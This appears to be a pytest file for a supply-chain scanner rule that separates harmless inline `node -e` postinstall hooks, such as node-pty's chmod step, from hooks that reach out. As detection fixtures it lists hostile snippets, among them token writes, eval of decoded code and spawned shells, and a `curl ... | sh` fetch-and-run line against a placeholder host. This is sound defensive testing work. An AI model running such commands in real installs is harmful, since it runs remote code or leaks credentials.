"""Policy v31: an inline `node -e` postinstall that only touches local files is npm's shell.

A package's postinstall is `node -e "..."` that walks node-pty's prebuilds with fs and path
and marks `spawn-helper` executable. npm ran it through `/bin/sh -c`, the rule counted that as
a shell the package opened, and then took the agent CLI's runtime API call as "the code that
ran".
"""

from __future__ import annotations

import pytest
from hyena_llm.semantic import _is_plain_lifecycle_run

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_lifecycle_shell_v20 import RULE, _run_with_shells
from tests.llm.test_local import make_input

NODE_PTY_POSTINSTALL = (
    "node -e \"const fs=require('fs'),path=require('path');"
    "const d=path.join(__dirname,'node_modules','node-pty','prebuilds');"
    "if(fs.existsSync(d))for(const a of fs.readdirSync(d)){"
    "const h=path.join(d,a,'spawn-helper');try{fs.chmodSync(h,0o755)}catch{}}\""
)


def test_the_postinstall_is_a_lifecycle_run() -> None:
    assert _is_plain_lifecycle_run(["/bin/sh", "-c", NODE_PTY_POSTINSTALL]) is True


def test_this_case_no_longer_chains_a_runtime_sink() -> None:
    value, _ = make_input()
    _run_with_shells(value, ["/bin/sh", "-c", NODE_PTY_POSTINSTALL])
    _sast(value, "outbound-http-request", entry_point="runtime")

    assert RULE not in _rules(value)


def test_an_inline_hook_that_carries_the_sink_still_chains() -> None:
    value, _ = make_input()
    _run_with_shells(value, ["/bin/sh", "-c", NODE_PTY_POSTINSTALL])
    _sast(value, "outbound-http-request", entry_point="postinstall")

    assert RULE in _rules(value)


@pytest.mark.parametrize(
    "code",
    [
        "require('https').get('https://x.invalid')",
        "require('child_process').execSync('id')",
        "spawnSync('sh')",
        "fetch('https://x.invalid')",
        "const m=require(name)",
        "require('fs').writeFileSync('o', process.env.NPM_TOKEN)",
        "eval(require('fs').readFileSync('p','utf8'))",
        "new Function(Buffer.from('YQ==','base64').toString())()",
        "require('node:net').connect(1,'x')",
        "import('https')",
    ],
)
def test_inline_code_that_can_reach_out_keeps_the_shell_counted(code: str) -> None:
    assert _is_plain_lifecycle_run(["/bin/sh", "-c", f'node -e "{code}"']) is False


def test_inline_code_chained_with_something_else_keeps_the_shell_counted() -> None:
    command = "node -e \"require('fs').chmodSync('a',0o755)\" && curl -s https://x.invalid | sh"
    assert _is_plain_lifecycle_run(["/bin/sh", "-c", command]) is False
